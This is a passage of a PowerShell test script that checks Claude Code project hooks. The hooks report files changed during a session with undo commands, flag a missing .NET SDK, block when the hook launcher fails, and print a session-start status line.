        @{ Name = 'stop: kit change already committed'; Do = { git -C $Proj switch -q -c stopcommit; Add-Content "$Proj/.claude/CLAUDE.md" 'x'; git -C $Proj -c user.name=t -c user.email=t@t.invalid commit -qam kit }; Want = '' }
        @{ Name = 'stop: second stop (stop_hook_active) with dirty kit'; Do = { Add-Content "$Proj/.claude/CLAUDE.md" 'x' }; Active = $true; Want = '' }
        @{ Name = 'stop: modified, not staged';         Do = { Add-Content "$Proj/.claude/CLAUDE.md" 'x' };                    Want = 'stop-check'
           Has = @('Before you finish, list these files for the user', "modified  .claude/CLAUDE.md  undo: git checkout HEAD -- '.claude/CLAUDE.md'", 'git checkout HEAD puts back the committed version'); Lacks = @('git rm -f deletes') }
        @{ Name = 'stop: modified and staged';          Do = { Add-Content "$Proj/.claude/CLAUDE.md" 'x'; git -C $Proj add .claude/CLAUDE.md }; Want = 'stop-check'
           Has = @("modified  .claude/CLAUDE.md  undo: git checkout HEAD -- '.claude/CLAUDE.md'") }
        @{ Name = 'stop: tracked file deleted';         Do = { Remove-Item "$Proj/.claude/CLAUDE.md" };                         Want = 'stop-check'
           Has = @("deleted  .claude/CLAUDE.md  undo: git checkout HEAD -- '.claude/CLAUDE.md'") }
        @{ Name = 'stop: deletion staged (git rm)';     Do = { git -C $Proj rm -q .claude/CLAUDE.md };                          Want = 'stop-check'
           Has = @("deleted  .claude/CLAUDE.md  undo: git checkout HEAD -- '.claude/CLAUDE.md'") }
        @{ Name = 'stop: new untracked file in eval/';  Do = { New-Item -ItemType Directory -Force "$Proj/eval" | Out-Null; Set-Content "$Proj/eval/x.md" 'x' }; Want = 'stop-check'
           Has = @("new  eval/x.md  undo: rm -- 'eval/x.md'") }
        @{ Name = 'stop: new staged file';              Do = { Set-Content "$Proj/.claude/n.md" 'x'; git -C $Proj add .claude/n.md }; Want = 'stop-check'
           Has = @("new  .claude/n.md  undo: git rm -f -- '.claude/n.md'", 'git rm -f deletes the new file from git and from disk; uncommitted edits the file had cannot be restored from git.'); Lacks = @('git checkout HEAD puts back the committed version') }
        @{ Name = 'stop: staged rename (git mv)';       Do = { git -C $Proj mv .claude/CLAUDE.md .claude/H.md };               Want = 'stop-check'
           Has = @("deleted  .claude/CLAUDE.md  undo: git checkout HEAD -- '.claude/CLAUDE.md'", "new  .claude/H.md  undo: git rm -f -- '.claude/H.md'", 'git checkout HEAD puts back the committed version', 'git rm -f deletes the new file from git and from disk; uncommitted edits the file had cannot be restored from git.') }
        @{ Name = 'stop: path with a space';            Do = { Set-Content "$Proj/.claude/a b.md" 'x' };                        Want = 'stop-check'
           Has = @("new  .claude/a b.md  undo: rm -- '.claude/a b.md'") }
        @{ Name = 'stop: path with a quote';            Do = { Set-Content "$Proj/.claude/it's.md" 'x' };                       Want = 'stop-check'; NoUndo = $true
           Has = @("new  .claude/it's.md  (undo: rm -- on this path; the name has a quote") }
        @{ Name = 'stop: 25 new files, list capped';    Do = { 1..25 | ForEach-Object { Set-Content "$Proj/.claude/f$_.md" 'x' } }; Want = 'stop-check'; NoUndo = $true
           Has = @('... and 5 more; run: git status -- .claude eval') }
        # K1: only what changed during the session.
        @{ Name = 'stop: untracked kit present before the session, read-only session'; Before = { Set-Content "$Proj/.claude/kitfile.md" 'k'; New-Item -ItemType Directory -Force "$Proj/eval" | Out-Null; Set-Content "$Proj/eval/e.md" 'e'; Add-Content "$Proj/.claude/CLAUDE.md" 'pre' }; Do = { }; Want = '' }
        @{ Name = 'stop: untracked kit file edited during the session (no rm undo)'; Before = { Set-Content "$Proj/.claude/kitfile.md" 'k' }; Do = { Add-Content "$Proj/.claude/kitfile.md" 'x' }; Want = 'stop-check'; NoUndo = $true
           Has = @('changed  .claude/kitfile.md  (no undo: it already differed from the last commit when the session began)', 'tell the user what you changed'); Lacks = @('rm -- ') }
        @{ Name = 'stop: tracked kit file already modified, edited again'; Before = { Add-Content "$Proj/.claude/CLAUDE.md" 'pre' }; Do = { Add-Content "$Proj/.claude/CLAUDE.md" 'x' }; Want = 'stop-check'; NoUndo = $true
           Has = @('changed  .claude/CLAUDE.md  (no undo'); Lacks = @('git checkout HEAD -- ') }
        @{ Name = 'stop: untracked kit file deleted during the session'; Before = { Set-Content "$Proj/.claude/kitfile.md" 'k' }; Do = { Remove-Item "$Proj/.claude/kitfile.md" }; Want = 'stop-check'; NoUndo = $true
           Has = @('deleted  .claude/kitfile.md  (no undo: it was untracked') }
        @{ Name = 'stop: pre-session kit change reverted during the session'; Before = { Add-Content "$Proj/.claude/CLAUDE.md" 'pre' }; Do = { git -C $Proj checkout -q HEAD -- .claude/CLAUDE.md }; Want = '' }
        @{ Name = 'stop: new file next to an untracked kit'; Before = { Set-Content "$Proj/.claude/kitfile.md" 'k' }; Do = { Set-Content "$Proj/.claude/n2.md" 'x' }; Want = 'stop-check'
           Has = @("new  .claude/n2.md  undo: rm -- '.claude/n2.md'"); Lacks = @('kitfile.md') }
    )
    $pass = 0; $fail = 0
    foreach ($o in $stopCases) {
        foreach ($sh in $(if ($o.Want -and -not $o.NoUndo) { $shells } else { @('none') })) {
            $n++
            Reset-TestRepo; git -C $Proj branch -q -D stopcommit 2>$null
            if ($o.Before) { & $o.Before }
            $start = Get-KitState
            [void](Start-Session "stop-$n")
            & $o.Do
            $changedState = Get-KitState
            $r = Invoke-Stop "stop-$n" ([bool]$o.Active)
            $why = @()
            if ($r.Got -ne $o.Want) { $why += "got:$(if ($r.Got) { $r.Got } else { 'allow' })" }
            foreach ($h in $o.Has) { if (-not $r.Msg.Contains($h)) { $why += "missing: $h" } }
            foreach ($l in $o.Lacks) { if ($r.Msg.Contains($l)) { $why += "should not contain: $l" } }
            if ($r.Msg -match 'FAKE') { $why += 'message echoes content' }
            if ((Get-KitState) -ne $changedState) { $why += 'hook changed the files' }
            if ($sh -ne 'none') {
                $undos = @([regex]::Matches($r.Msg, '(?m)undo: (.+)$') | ForEach-Object { $_.Groups[1].Value.Trim() })
                if (-not $undos) { $why += 'no undo given' }
                Push-Location $Proj
                try { foreach ($u in $undos) { if ($sh -eq 'bash') { bash -c $u 2>&1 | Out-Null } else { pwsh -NoProfile -Command $u 2>&1 | Out-Null } } } finally { Pop-Location }
                if ((Get-KitState) -ne $start) { $why += "undo in $sh did not restore the files" }
                if (-not $o.Before -and (git -C $Proj status --porcelain -- .claude eval)) { $why += "undo in $sh left git status dirty" }
            }
            $ok = $why.Count -eq 0
            if ($ok) { $pass++ } else { $fail++ }
            $rows.Add([pscustomobject]@{ ok = $(if ($ok) { 'PASS' } else { 'FAIL' }); set = 'stop'; branch = ''; tool = $sh; input = $o.Name; expected = $(if ($o.Want) { $o.Want } else { 'allow' }); actual = $(if ($ok) { 'ok' } else { $why -join '; ' }); ms = $r.Ms })
        }
    }
    Reset-TestRepo; git -C $Proj branch -q -D stopcommit 2>$null
    (Get-Content "$Proj/.git/info/exclude") | Where-Object { $_ -ne '.claude/settings.local.json' } | Set-Content "$Proj/.git/info/exclude"

    # Blocks again only when the list changes; the state file is in the temp folder, outside the repo.
    function Add-StopRow([string]$Name, [bool]$Ok, [string]$Actual) {
        if ($Ok) { $script:pass++ } else { $script:fail++ }
        $rows.Add([pscustomobject]@{ ok = $(if ($Ok) { 'PASS' } else { 'FAIL' }); set = 'stop'; branch = ''; tool = ''; input = $Name; expected = ''; actual = $Actual })
    }
    $sid = 'stop-repeat'; $st = Get-StopState $sid
    [void](Start-Session $sid)
    Add-Content "$Proj/.claude/CLAUDE.md" 'x'
    $r1 = Invoke-Stop $sid; $r2 = Invoke-Stop $sid
    Add-StopRow 'stop: same list again is allowed' ($r1.Got -eq 'stop-check' -and $r2.Got -eq '') "1st:$($r1.Got) 2nd:$($r2.Got)"
    Add-StopRow 'stop: state file in this run''s own temp folder, not in the repo' ((Test-Path $st) -and $st.StartsWith($StateRoot) -and -not $st.StartsWith($Proj) -and -not (git -C $Proj status --porcelain --ignored -- .claude eval | Select-String 'stop-check')) $st
    Set-Content "$Proj/eval/y.md" 'y' -ErrorAction SilentlyContinue; if (-not (Test-Path "$Proj/eval")) { New-Item -ItemType Directory "$Proj/eval" | Out-Null; Set-Content "$Proj/eval/y.md" 'y' }
    $r3 = Invoke-Stop $sid
    Add-StopRow 'stop: list changed, blocks again' ($r3.Got -eq 'stop-check' -and $r3.Msg.Contains("new  eval/y.md")) "3rd:$($r3.Got)"
    Reset-TestRepo
    $r4 = Invoke-Stop $sid
    Add-StopRow 'stop: clean again clears the state' ($r4.Got -eq '' -and -not (Test-Path $st)) "clean:$($r4.Got) state:$(Test-Path $st)"
    Add-Content "$Proj/.claude/CLAUDE.md" 'x'
    $r5 = Invoke-Stop $sid
    Add-StopRow 'stop: same change after a clean stop blocks again' ($r5.Got -eq 'stop-check') "again:$($r5.Got)"
    Reset-TestRepo; Remove-Item -Recurse -Force (Split-Path $st -Parent) -ErrorAction SilentlyContinue

    # K1: a second session-start with the same id (resume, compact) keeps the first snapshot.
    $sp = Get-SnapPath 'stop-keep'
    [void](Start-Session 'stop-keep'); $first = Get-Content -Raw $sp
    Add-Content "$Proj/.claude/CLAUDE.md" 'x'
    [void](Start-Session 'stop-keep'); $kept = ((Get-Content -Raw $sp) -eq $first)
    $rk = Invoke-Stop 'stop-keep'
    Add-StopRow 'stop: second session-start with the same id keeps the first snapshot' ($kept -and $rk.Got -eq 'stop-check') "kept:$kept got:$($rk.Got)"
    Add-StopRow 'stop: snapshot in the temp state folder, not in the repo, no content' ($sp.StartsWith($StateRoot) -and -not $sp.StartsWith($Proj) -and -not ($first -match 'FAKE') -and -not (git -C $Proj status --porcelain --ignored -- .claude eval | Select-String 'snapshot')) $sp
    Reset-TestRepo
    # K1: no snapshot for the session (session-start did not run): silent, even with a dirty kit.
    Add-Content "$Proj/.claude/CLAUDE.md" 'x'; New-Item -ItemType Directory -Force "$Proj/eval" | Out-Null; Set-Content "$Proj/eval/z.md" 'z'
    $rn = Invoke-Stop 'stop-nosnap'
    Add-StopRow 'stop: no snapshot, dirty kit: silent' ($rn.Got -eq '' -and -not $rn.Msg) "got:$($rn.Got)"
    Reset-TestRepo

    # No usable session_id: there is nowhere to keep the "already reported" state, so the stop is always allowed.
    [void](Start-Session 'stop-sid-control')
    Add-Content "$Proj/.claude/CLAUDE.md" 'x'
    $noSid = @(
        @{ Name = 'stop: session_id missing, dirty kit'; Event = @{ hook_event_name = 'Stop'; cwd = $Proj; stop_hook_active = $false } }
        @{ Name = 'stop: session_id empty, dirty kit';   Event = @{ session_id = ''; hook_event_name = 'Stop'; cwd = $Proj; stop_hook_active = $false } }
        @{ Name = 'stop: session_id only symbols';       Event = @{ session_id = '../..'; hook_event_name = 'Stop'; cwd = $Proj; stop_hook_active = $false } }
        @{ Name = 'stop: session_id not a string';       Event = @{ session_id = 42; hook_event_name = 'Stop'; cwd = $Proj; stop_hook_active = $false } }
    )
    foreach ($c in $noSid) { $r = Invoke-Hook 'stop-check.ps1' $c.Event; Add-StopRow $c.Name ($r.Got -eq '') "got:$($r.Got)" }
    $ctl = Invoke-Stop 'stop-sid-control'
    Add-StopRow 'stop: same dirty kit with a session_id blocks' ($ctl.Got -eq 'stop-check') "got:$($ctl.Got)"
    Reset-TestRepo; Remove-Item -Recurse -Force (Split-Path (Get-StopState 'stop-sid-control') -Parent) -ErrorAction SilentlyContinue

    # A repo with no commit yet: everything is new.
    $fresh = Join-Path $root 'fresh'; New-Item -ItemType Directory -Force "$fresh/.claude" | Out-Null
    git -C $fresh init -q -b feature/x
    $fs = Start-Session 'stop-fresh' $fresh
    Set-Content "$fresh/.claude/CLAUDE.md" 'FAKE'
    $env:CLAUDE_PROJECT_DIR = $fresh
    $r = Invoke-Hook 'stop-check.ps1' @{ session_id = 'stop-fresh'; hook_event_name = 'Stop'; cwd = $fresh; stop_hook_active = $false }
    $env:CLAUDE_PROJECT_DIR = $Proj
    Add-StopRow 'stop: repo with no commit yet' ($r.Got -eq 'stop-check' -and $r.Msg.Contains("new  .claude/CLAUDE.md  undo: rm -- '.claude/CLAUDE.md'") -and $r.Msg -notmatch 'FAKE') $r.Got

    # Errors: block once with stop-check-error; never on the second stop.
    $nogit = Join-Path $root 'nogit-stop'; New-Item -ItemType Directory -Force $nogit | Out-Null
    $es = Get-SnapPath 'stop-err'; New-Item -ItemType Directory -Force (Split-Path $es -Parent) | Out-Null; Set-Content $es "#code`t0"   # a snapshot exists
    $env:CLAUDE_PROJECT_DIR = $nogit; $env:GIT_CEILING_DIRECTORIES = $root
    $e1 = Invoke-Hook 'stop-check.ps1' @{ session_id = 'stop-err'; hook_event_name = 'Stop'; cwd = $nogit; stop_hook_active = $false }
    $e2 = Invoke-Hook 'stop-check.ps1' @{ session_id = 'stop-err'; hook_event_name = 'Stop'; cwd = $nogit; stop_hook_active = $true }
    $env:CLAUDE_PROJECT_DIR = $Proj; Remove-Item Env:GIT_CEILING_DIRECTORIES
    Add-StopRow 'stop: not a git repo, first stop' ($e1.Got -eq 'stop-check-error') $e1.Got
    Add-StopRow 'stop: not a git repo, second stop allowed' ($e2.Got -eq '') $e2.Got
    $env:CLAUDE_PROJECT_DIR = $nogit; $env:GIT_CEILING_DIRECTORIES = $root
    $e3 = Invoke-Hook 'stop-check.ps1' @{ hook_event_name = 'Stop'; cwd = $nogit; stop_hook_active = $false }
    $env:CLAUDE_PROJECT_DIR = $Proj; Remove-Item Env:GIT_CEILING_DIRECTORIES
    Add-StopRow 'stop: error with no session_id is allowed (catch)' ($e3.Got -eq '') $e3.Got
    Push-Location $Proj
    try { $bad = & $HookCall 'not json' (Get-StartCommand 'stop-check' '' $KitRunIn) $Interp $Ps51 } finally { Pop-Location }
    Add-StopRow 'stop: bad input (no session_id) is allowed' ($bad.Code -eq 0 -and -not $bad.Msg) "exit$($bad.Code)"
    $counts['stop check'] = "$pass pass, $fail fail"

    # Timing (not a pass/fail): median of 10 runs, clean and dirty, next to a pwsh start that does nothing.
    function Get-Median([long[]]$Ms) { $s = @($Ms | Sort-Object); return $s[[int][Math]::Floor($s.Count / 2)] }
    $noopExe = if ($Interp -eq 'ps51') { $Ps51 } else { 'pwsh' }
    $noop = Get-Median @(1..10 | ForEach-Object { $sw = [Diagnostics.Stopwatch]::StartNew(); '{}' | & $noopExe -NoProfile -NonInteractive -Command 'exit 0'; $sw.ElapsedMilliseconds })
    1..10 | ForEach-Object { [void](Start-Session "stop-time-c$_"); [void](Start-Session "stop-time-d$_") }
    $clean = Get-Median @(1..10 | ForEach-Object { (Invoke-Stop "stop-time-c$_").Ms })
    Add-Content "$Proj/.claude/CLAUDE.md" 'x'
    $dirty = Get-Median @(1..10 | ForEach-Object { (Invoke-Stop "stop-time-d$_").Ms })
    Reset-TestRepo
    Get-ChildItem (Join-Path $StateRoot 'claude-kit-check') -Directory -Filter 'stop-*' -ErrorAction SilentlyContinue | Remove-Item -Recurse -Force
    $timing = "stop-check median of 10 ($Interp, through kit-run.ps1): clean $clean ms, dirty $dirty ms ($noopExe start alone $noop ms)"

    # ---- 2c+. stop-check, .NET SDK missing: C# or project files changed and no dotnet on PATH. Blocks once per list,
    # offers winget only on Windows, and stays quiet when dotnet is found.
    function Set-Dotnet([bool]$On) {
        if ($Interp -eq 'ps51') { $env:KIT_PATH_ADD = $(if ($On) { "$shim`:$FakeBin" } else { $shim }) }
        else { $env:PATH = $(if ($On) { "$FakeBin$([IO.Path]::PathSeparator)$NoDotnetPath" } else { $NoDotnetPath }) }
    }
    $pass = 0; $fail = 0
    Reset-TestRepo; Set-Dotnet $false
    foreach ($i in 1..3) { [void](Start-Session "dn-$i") }           # snapshots taken with no dotnet: code list included
    Add-Content "$Proj/PhoenixWin/A.cs" '// x'
    $d1 = Invoke-Stop 'dn-1'; $d2 = Invoke-Stop 'dn-1'
    $wantWinget = ($Interp -eq 'ps51')
    $hasWinget = $d1.Msg.Contains('winget install --id Microsoft.DotNet.SDK.10 -e --source winget')
    Add-StopRow 'stop: .cs changed, no dotnet: dotnet-missing' ($d1.Got -eq 'dotnet-missing' -and $d1.Msg.Contains('.NET 10 SDK is needed') -and $d1.Msg.Contains('only after the user approves')) $d1.Got
    Add-StopRow "stop: dotnet-missing offers winget only on Windows ($Interp)" ($hasWinget -eq $wantWinget) "winget:$hasWinget"
    Add-StopRow 'stop: same .cs list again is allowed' ($d2.Got -eq '') $d2.Got
    Add-Content "$Proj/.claude/CLAUDE.md" 'x'
    $d3 = Invoke-Stop 'dn-2'
    Add-StopRow 'stop: kit change and .cs change: both reported at once' ($d3.Got -eq 'stop-check' -and $d3.Msg.Contains('[kit] dotnet-missing:')) $d3.Got
    Set-Dotnet $true
    $d4 = Invoke-Stop 'dn-3'
    Add-StopRow 'stop: .cs changed, dotnet found: no dotnet message' ($d4.Got -eq 'stop-check' -and -not $d4.Msg.Contains('dotnet-missing')) $d4.Got
    Reset-TestRepo
    Set-Dotnet $false
    [void](Start-Session 'dn-4')
    $d5 = Invoke-Stop 'dn-4'
    Add-StopRow 'stop: nothing changed, no dotnet: allowed' ($d5.Got -eq '') $d5.Got
    # K1: C# changed before the session: not reported; a new C# file during the session: reported.
    Add-Content "$Proj/PhoenixWin/A.cs" '// pre'
    [void](Start-Session 'dn-5')
    $d6 = Invoke-Stop 'dn-5'
    Add-StopRow 'stop: .cs changed before the session, no dotnet: silent' ($d6.Got -eq '') $d6.Got
    Set-Content "$Proj/PhoenixWin/New.cs" 'class N { }'
    $d7 = Invoke-Stop 'dn-5'
    Add-StopRow 'stop: new .cs during the session, no dotnet: dotnet-missing' ($d7.Got -eq 'dotnet-missing' -and $d7.Msg.Contains('1 C# or project file(s) changed during this session')) "$($d7.Got)"
    Remove-Item "$Proj/PhoenixWin/New.cs" -Force
    Set-Dotnet $true
    [void](Start-Session 'dn-6')                                    # dotnet found at the start: no code list
    Set-Dotnet $false
    Set-Content "$Proj/PhoenixWin/New.cs" 'class N { }'
    $d8 = Invoke-Stop 'dn-6'
    Add-StopRow 'stop: snapshot without a code list (dotnet found at the start): silent' ($d8.Got -eq '') $d8.Got
    Remove-Item "$Proj/PhoenixWin/New.cs" -Force
    Reset-TestRepo
    Set-Dotnet $true
    Get-ChildItem (Join-Path $StateRoot 'claude-kit-check') -Directory -Filter 'dn-*' -ErrorAction SilentlyContinue | Remove-Item -Recurse -Force
    $counts['stop dotnet-missing'] = "$pass pass, $fail fail"

    # ---- 2f. Launcher (kit-run.ps1): passes the hook's verdict through; blocks (exit 2, [kit] guard-error) when it
    # can't run the hook; a launcher that can't start at all is not a verdict, so onFailure "block" blocks.
    $pass = 0; $fail = 0
    function Add-Case([string]$Set, [string]$Name, [bool]$Ok, [string]$Actual) {
        if ($Ok) { $script:pass++ } else { $script:fail++ }
        $rows.Add([pscustomobject]@{ ok = $(if ($Ok) { 'PASS' } else { 'FAIL' }); set = $Set; branch = ''; tool = ''; input = $Name; expected = ''; actual = $Actual })
    }
    $ev = @{ session_id = 'test-session'; hook_event_name = 'PreToolUse'; cwd = $Proj; tool_name = 'Bash'; tool_input = @{ command = 'sqlcmd -Q x' } }
    $r = Invoke-Hook 'guard-commands' $ev
    Add-Case 'launcher' "block verdict passed through ($Interp)" ($r.Got -eq 'database') $r.Got
    $ev.tool_input = @{ command = 'git status' }
    $r = Invoke-Hook 'guard-commands' $ev
    Add-Case 'launcher' "allow passed through ($Interp)" ($r.Got -eq '' -and $r.Code -eq 0) $r.Got
    $r = Invoke-Hook 'no-such-hook' $ev
    Add-Case 'launcher' 'missing hook script: blocked' ($r.Got -eq 'guard-error' -and $r.Msg.Contains('no-such-hook.ps1 was not found') -and $r.Msg.Contains('do not retry')) $r.Got
    $r = Invoke-Hook 'Bad.Name' $ev
    Add-Case 'launcher' 'hook name with other characters: blocked' ($r.Got -eq 'guard-error') $r.Got
    $r = Invoke-Hook '' $ev
    Add-Case 'launcher' 'no hook named: blocked' ($r.Got -eq 'guard-error') $r.Got
    # A hook that fails outside its own checks (an error the hook doesn't catch): the launcher blocks.
    $fh = Join-Path $root 'fakehooks'; New-Item -ItemType Directory -Force $fh | Out-Null
    Copy-Item $KitRun $fh; Set-Content (Join-Path $fh 'boom.ps1') 'throw "FAKE failure"'
    Push-Location $Proj
    $fhRun = Join-Path $fh 'kit-run.ps1'; if ($Interp -eq 'ps51') { $fhRun = ConvertTo-Win $fhRun }
    try { $r = & $HookCall '{}' (Get-StartCommand 'boom' '' $fhRun) $Interp $Ps51 } finally { Pop-Location }
    Add-Case 'launcher' 'launcher error (hook throws): blocked, no content echoed' ($r.Got -eq 'guard-error' -and $r.Msg -notmatch 'FAKE') "$($r.Got) $($r.Msg)"
    # The launcher file missing: the settings.json text (CLAUDE_PROJECT_DIR = the test repo, which has no kit-run.ps1)
    # catches it and exits 2. (-File is not used: Windows PowerShell 5.1 exits 0 for a missing -File script.)
    $ev = @{ session_id = 'test-session'; hook_event_name = 'PreToolUse'; cwd = $Proj; tool_name = 'Bash'; tool_input = @{ command = 'git status' } }
    $json = $(if ($Interp -eq 'ps51') { $e2 = $ev.Clone(); $e2.cwd = ConvertTo-Win $Proj; $e2 } else { $ev }) | ConvertTo-Json -Compress
    Push-Location $Proj
    try {
        $m1 = & $HookCall $json (Get-StartCommand 'guard-commands') $Interp $Ps51
        $m2 = & $HookCall $json (Get-StartCommand 'stop-check') $Interp $Ps51
        $m3 = & $HookCall $json (Get-StartCommand 'session-start') $Interp $Ps51
    } finally { Pop-Location }
    Add-Case 'launcher' "missing launcher, guard hook: blocked (exit $($m1.Code))" ($m1.Got -eq 'guard-error' -and $m1.Msg.Contains('kit launcher (.claude/hooks/kit-run.ps1) could not start')) "$($m1.Got) $($m1.Msg)"
    Add-Case 'launcher' "missing launcher, stop: non-blocking error (exit $($m2.Code))" ($m2.Code -eq 1 -and $m2.Msg.Contains('stop-check-error')) "exit$($m2.Code)"
    Add-Case 'launcher' "missing launcher, session start: silent (exit $($m3.Code))" ($m3.Code -eq 0 -and -not $m3.Msg) "exit$($m3.Code) $($m3.Msg)"
    # The settings text finds the launcher through CLAUDE_PROJECT_DIR: a project folder with the kit's hooks in it.
    $pc = Join-Path $root "proj copy's"; New-Item -ItemType Directory -Force "$pc/.claude" | Out-Null; Copy-Item -Recurse $Hooks "$pc/.claude/hooks"
    $savedPd = $env:CLAUDE_PROJECT_DIR; $env:CLAUDE_PROJECT_DIR = $pc
    $ev.tool_input = @{ command = 'sqlcmd -Q x' }
    $json = $(if ($Interp -eq 'ps51') { $e2 = $ev.Clone(); $e2.cwd = ConvertTo-Win $Proj; $e2 } else { $ev }) | ConvertTo-Json -Compress
    Push-Location $Proj
    try { $m4 = & $HookCall $json (Get-StartCommand 'guard-commands') $Interp $Ps51 } finally { Pop-Location; $env:CLAUDE_PROJECT_DIR = $savedPd }
    Add-Case 'launcher' 'settings text, project path with a space and a quote: verdict passed through' ($m4.Got -eq 'database') "$($m4.Got) $($m4.Msg)"
    if ($Interp -eq 'pwsh') {
        # Linux and WSL: "powershell" is a link to pwsh (install.md). The launcher runs the hook in-process: no loop.
        $lnDir = Join-Path $root 'pslink'; New-Item -ItemType Directory -Force $lnDir | Out-Null
        $ln = Join-Path $lnDir 'powershell'
        New-Item -ItemType SymbolicLink -Path $ln -Target (Get-Command pwsh).Source | Out-Null
        $json = @{ session_id = 'test-session'; hook_event_name = 'PreToolUse'; cwd = $Proj; tool_name = 'Bash'; tool_input = @{ command = 'sqlcmd -Q x' } } | ConvertTo-Json -Compress
        $sw = [Diagnostics.Stopwatch]::StartNew()
        $o = $json | & $ln -NoProfile -NonInteractive -ExecutionPolicy Bypass -Command (Get-StartCommand 'guard-commands' '' $KitRun) 2>&1; $lc = $LASTEXITCODE; $sw.Stop()
        Add-Case 'launcher' "powershell = link to pwsh: runs once, verdict kept ($($sw.ElapsedMilliseconds) ms)" ($lc -eq 2 -and ($o | Out-String) -match '^\[kit\] database:' -and $sw.ElapsedMilliseconds -lt 15000) "exit$lc"
        $o = '{}' | & $ln -NoProfile -NonInteractive -ExecutionPolicy Bypass -Command (Get-StartCommand 'session-start' '' $KitRun) 2>&1
        $t = (($o | Out-String) | ConvertFrom-Json).hookSpecificOutput.additionalContext
        Add-Case 'launcher' 'powershell = link to pwsh: session line printed, no winget offer' ($t -match '^Phoenix kit: ' -and $t -notmatch 'winget') $t
    }
    $counts['launcher'] = "$pass pass, $fail fail"

    # ---- 2g. session-start: one status line; on Windows 5.1 without pwsh and without the decline marker, the
    # PowerShell 7 offer. Never blocks, prints nothing on an error. ps7-offer.ps1 -Decline writes the marker.
    $pass = 0; $fail = 0
    function Get-Start([string]$Dir = $Proj) {
        $saved = $env:CLAUDE_PROJECT_DIR; $env:CLAUDE_PROJECT_DIR = $Dir
        try { $r = Invoke-Hook 'session-start' @{ session_id = 'test-session'; hook_event_name = 'SessionStart'; cwd = $Dir; source = 'startup' } } finally { $env:CLAUDE_PROJECT_DIR = $saved }
        $ctx = $null; try { $ctx = ($r.Msg | ConvertFrom-Json).hookSpecificOutput.additionalContext } catch { }
        return [pscustomobject]@{ Code = $r.Code; Raw = $r.Msg; Text = [string]$ctx; Ms = $r.Ms }
    }
    $lad = Join-Path $root 'localappdata'; New-Item -ItemType Directory -Force $lad | Out-Null
    $env:KIT_TEST_LAD = $lad
    $offer = 'winget install --id Microsoft.PowerShell -e --source winget'
    $lead = '^Phoenix kit: notes testnote \(verified at abc1234; read the one for the area before answering\); branch feature/x \(protected: no\)\.'
    $st = Get-Start
    Add-Case 'session' "line leads with notes and verified-at, then branch ($Interp)" ($st.Code -eq 0 -and $st.Text -match $lead -and $st.Text.Contains('do not repeat it to the user unless it matters') -and -not $st.Text.Contains('.NET SDK') -and $st.Text -notmatch 'FAKE') $st.Raw
    Add-Case 'session' 'one line, no guards or PowerShell version unless the offer applies' (($st.Text -notmatch '[\r\n]') -and ($Interp -eq 'ps51' -or -not $st.Text.Contains('PowerShell'))) $st.Text
    if ($Interp -eq 'ps51') {
        Add-Case 'session' '5.1, no pwsh, no marker: offer FIRST, exact winget command, decline step' ($st.Text.Contains('PowerShell 7 offer (do this FIRST') -and $st.Text.Contains('(phx-find, sql-refs and pricing-copies) run only on PowerShell 7') -and $st.Text.Contains('Until PowerShell 7 is installed: search C#') -and $st.Text.Contains($offer) -and $st.Text.Contains('only if the user says yes') -and $st.Text.Contains('continue on the built-in Windows PowerShell 5.1') -and $st.Text.Contains('powershell -NoProfile -ExecutionPolicy Bypass -File .claude/scripts/ps7-offer.ps1 -Decline')) $st.Text
        # pwsh installed (a pwsh.exe on PATH): no offer, and the guards still run on 5.1 (no handover).
        $fp = Join-Path $root 'fakepwsh'; New-Item -ItemType Directory -Force $fp | Out-Null; Set-Content (Join-Path $fp 'pwsh.exe') 'FAKE'
        $env:KIT_PATH_ADD = "$shim`:$FakeBin`:$fp"
        $st2 = Get-Start
        $ev = @{ session_id = 'test-session'; hook_event_name = 'PreToolUse'; cwd = $Proj; tool_name = 'Bash'; tool_input = @{ command = 'sqlcmd -Q x' } }
        $g = Invoke-Hook 'guard-commands' $ev
        Set-Dotnet $true
        Add-Case 'session' '5.1 with pwsh.exe on PATH: no offer, no PowerShell mention, guards stay on 5.1 (no handover)' ($st2.Text -match $lead -and -not $st2.Text.Contains('offer') -and -not $st2.Text.Contains('PowerShell') -and $g.Got -eq 'database') "$($st2.Text) | $($g.Got)"
        # The user declines: ps7-offer.ps1 -Decline writes the marker under %LOCALAPPDATA%; then no offer.
        Push-Location $Proj
        try {
            $po = & $Ps51 -NoProfile -NonInteractive -ExecutionPolicy Bypass -Command "`$env:LOCALAPPDATA = `$env:KIT_TEST_LAD; & '$(ConvertTo-Win (Join-Path (Split-Path $Hooks -Parent) 'scripts/ps7-offer.ps1'))' -Decline; exit `$LASTEXITCODE" 2>&1; $pc = $LASTEXITCODE
        } finally { Pop-Location }
        $marker = Join-Path $lad 'claude-kit/ps7-declined'
        Add-Case 'session' 'ps7-offer -Decline writes the marker in LOCALAPPDATA (outside the repo)' ($pc -eq 0 -and (Test-Path $marker) -and ($po | Out-String).Contains('recorded') -and -not (git -C $Proj status --porcelain --ignored)) "exit$pc $po"
        $st3 = Get-Start
        Add-Case 'session' 'after a decline: no offer, but every session names the scripts that cannot run and the fallback (v0.7.5)' ($st3.Text -match $lead -and -not $st3.Text.Contains('offer') -and $st3.Text.Contains('phx-find, sql-refs and pricing-copies cannot run here') -and $st3.Text.Contains('glob *.sql') -and $st3.Text.Contains('say in the answer which of those checks were skipped') -and ($st3.Text -notmatch '[\r\n]')) $st3.Text
    } else {
        Add-Case 'session' 'not Windows: no PowerShell 7 offer, no winget' (-not $st.Text.Contains('offer') -and -not $st.Text.Contains('winget')) $st.Text
        $po = & pwsh -NoProfile -NonInteractive -File (Join-Path (Split-Path $Hooks -Parent) 'scripts/ps7-offer.ps1') -Decline 2>&1; $pc = $LASTEXITCODE
        Add-Case 'session' 'ps7-offer -Decline off Windows: nothing recorded' ($pc -eq 0 -and ($po | Out-String).Contains('not Windows') -and -not (Test-Path (Join-Path $lad 'claude-kit'))) "exit$pc $po"
    }
    Switch-TestBranch 'Staging'
    $st = Get-Start
    Add-Case 'session' 'protected branch: protected yes' ($st.Text -match 'branch Staging \(protected: yes\)') $st.Text
    Switch-TestBranch 'DETACHED'
    $st = Get-Start
    Add-Case 'session' 'detached HEAD: protected yes' ($st.Text -match 'branch detached HEAD \(protected: yes\)') $st.Text
    git -C $Proj checkout -q feature/x
    Set-Dotnet $false
    $st = Get-Start
    Set-Dotnet $true
    Add-Case 'session' 'no dotnet on PATH: .NET SDK not found' ($st.Text -match '\.NET SDK not found, so builds cannot run here\.') $st.Text
    $nd = Join-Path $Proj '.claude/docs'; Move-Item $nd "$nd.away"
    $st = Get-Start
    Move-Item "$nd.away" $nd
